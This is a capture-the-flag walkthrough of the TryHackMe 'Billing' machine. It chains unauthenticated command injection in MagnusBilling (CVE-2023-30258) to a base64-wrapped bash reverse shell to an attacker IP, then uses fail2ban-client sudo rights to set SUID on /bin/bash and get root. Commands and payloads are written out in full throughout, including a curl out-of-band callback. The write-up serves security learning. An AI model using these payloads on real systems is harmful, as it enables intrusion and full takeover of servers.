# [ FIELD NOTES // TryHackMe: Billing ]
> `target :: 10.129.173.196` | `class :: pre-auth RCE -> misconfigured sudo -> root`
> `operator :: Kyle.exe`

---

## 00 // Recon

Standard sweep first — full port range, fast.

```bash
sudo nmap -p- --min-rate=10000 -Pn 10.129.173.196 -oN nmap-ports
```

```
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
3306/tcp open  mysql
5038/tcp open  unknown
```

Version/script scan on the four:

```bash
sudo nmap -p22,80,3306,5038 -sC -sV -oN billing-initial 10.129.173.196
```

```
22/tcp   open  ssh      OpenSSH 9.2p1 Debian 2+deb12u6
80/tcp   open  http     Apache httpd 2.4.62 (Debian) -- title: MagnusBilling
3306/tcp open  mysql    MariaDB 10.3.23 or earlier (unauthorized)
5038/tcp open  asterisk Asterisk Call Manager 2.10.6
```

Signal's clear: web billing portal + MySQL + Asterisk Call Manager on 5038 = **VoIP billing stack**. `robots.txt` confirms the app path:

```bash
curl -i 10.129.173.196/robots.txt
# Disallow: /mbilling/
```

Root redirects there too (`Location: ./mbilling`). Directory brute-force on the site root turned up nothing beyond the obvious (`.htaccess`, `robots.txt`, `index.php` -> redirect) — the real surface is *inside* `/mbilling/`, not around it.

---

## 01 // Fingerprinting the App

Pulled the README straight off the webroot:

```bash
curl -s http://10.129.173.196/mbilling/README.md
```

Confirmed: **MagnusBilling 7.x.x**, VoIP billing system built on Yii + ExtJS6, fronting an Asterisk backend. No exact patch version exposed, but "MagnusBilling 7" + unauthenticated is enough to go hunting.

```bash
searchsploit magnusbilling
```

```
MagnusSolution magnusbilling 7.3.0 - Command Injection | multiple/webapps/52170.txt
```

```bash
searchsploit -x multiple/webapps/52170.txt
```

**CVE-2023-30258** — unauthenticated command injection in `lib/icepay/icepay.php`, a payment-gateway callback endpoint (which is *why* it's pre-auth — external payment providers hit this endpoint directly, no session required). The `democ` parameter gets concatenated straight into a shell command with no sanitization.

PoC template:
```
http://magnusbilling/lib/icepay/icepay.php?democ=testfile; id > /tmp/injected.txt
```

---

## 02 // Confirming Blind RCE (OOB Callback)

Rather than trust a write-to-disk PoC I can't read yet, confirmed execution out-of-band — inject a `curl` call back to a listener I control:

```bash
# listener
python3 -m http.server 8000

# injection
curl -G "http://10.129.173.196/mbilling/lib/icepay/icepay.php" \
  --data-urlencode "democ=testfile; curl http://192.168.139.144:8000/pwned"
```

Listener caught it:
```
10.129.173.196 - - [11/Aug/2026 23:58:34] "GET /pwned.txt HTTP/1.1" 404 -
```

The inbound request originated from the target itself — RCE confirmed. Worth noting: it hit `/pwned.txt`, not `/pwned` — the vulnerable code appends `.txt` to whatever lands in `democ` (almost certainly intended for a receipt/log filename), which becomes relevant in the next step.

---

## 03 // Reverse Shell

Standard bash one-liner, base64-wrapped to dodge shell-metacharacter mangling through the URL:

```bash
echo -n 'bash -i >& /dev/tcp/192.168.139.144/4444 0>&1' | base64 -w0
# YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjEzOS4xNDQvNDQ0NCAwPiYx
```

First attempt failed:
```
bash: line 1: 1.txt: ambiguous redirect
```

Confirms the `.txt` append theory from step 02 — the app was tacking `.txt` onto the end of my payload (`...0>&1` -> `...0>&1.txt`), breaking the redirect syntax. Fixed by commenting out whatever gets appended, with a trailing `#`:

```bash
nc -lvnp 4444
```

```bash
curl -G "http://10.129.173.196/mbilling/lib/icepay/icepay.php" \
  --data-urlencode 'democ=testfile; bash -c "$(echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjEzOS4xNDQvNDQ0NCAwPiYx | base64 -d)" #'
```

Shell landed as `asterisk`:
```
asterisk@ip-10-129-173-196:/var/www/html/mbilling/lib/icepay$
```

Stabilized with the standard pty upgrade:
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm
```

**User flag:** `/home/magnus/user.txt` -> `THM{[REDACTED]}`

---

## 04 // Privesc — Abusing fail2ban-client

```bash
sudo -l
```

```
User asterisk may run the following commands on ip-10-129-173-196:
    (ALL) NOPASSWD: /usr/bin/fail2ban-client
```

Full, unauthenticated root access to `fail2ban-client`. This is the control interface for fail2ban — the service that bans IPs after repeated failed auth attempts. Each monitored "jail" has configurable **actions**, and actions are just shell command templates fail2ban executes (as root) when a ban fires. If you can define an action's `actionban` command, and you can trigger a ban, you get arbitrary root command execution.

```bash
sudo fail2ban-client status
```

```
Jail list: ast-cli-attck, ast-hgc-200, asterisk-iptables, asterisk-manager,
           ip-blacklist, mbilling_ddos, mbilling_login, sshd
```

Picked `sshd`, checked its actions, then registered a custom one:

```bash
sudo fail2ban-client get sshd actions
# iptables-multiport

sudo fail2ban-client set sshd addaction rootshell
sudo fail2ban-client set sshd action rootshell actionban "chmod +s /bin/bash"
sudo fail2ban-client set sshd banip 1.2.3.4
```

The manual `banip` call triggers `actionban` for every registered action on the jail, including the custom one — firing `chmod +s /bin/bash` as root.

```bash
ls -la /bin/bash
# -rwsr-sr-x 1 root root 1265648 Apr 18 2025 /bin/bash

/bin/bash -p
# bash-5.2#
```

`id` confirms `uid=0(root)`.

---

## 05 // Root

```bash
cat /root/root.txt
```

---

## TL;DR — Chain Summary

```
[unauth RCE: CVE-2023-30258 / icepay.php democ param]
        v
[foothold as asterisk via base64 reverse shell]
        v
[sudo -l: NOPASSWD fail2ban-client]
        v
[custom fail2ban action -> chmod +s /bin/bash via manual ban trigger]
        v
[root via SUID bash]
```

**Takeaways:**
- Payment-gateway callback endpoints are a common blind spot — they're *designed* to be reachable pre-auth, which makes unsanitized input there especially dangerous.
- Blind RCE is worth confirming out-of-band before committing to a reverse shell payload — cheap insurance, and it surfaced the `.txt`-append quirk that would've otherwise cost a failed shell attempt with no feedback.
- `fail2ban-client` with NOPASSWD sudo is a GTFOBins-style root primitive: any tool that lets an unprivileged user *define arbitrary commands the tool itself will run as root* is a privesc vector, security tooling included.

---
`[ EOF // Kyle.exe ]`
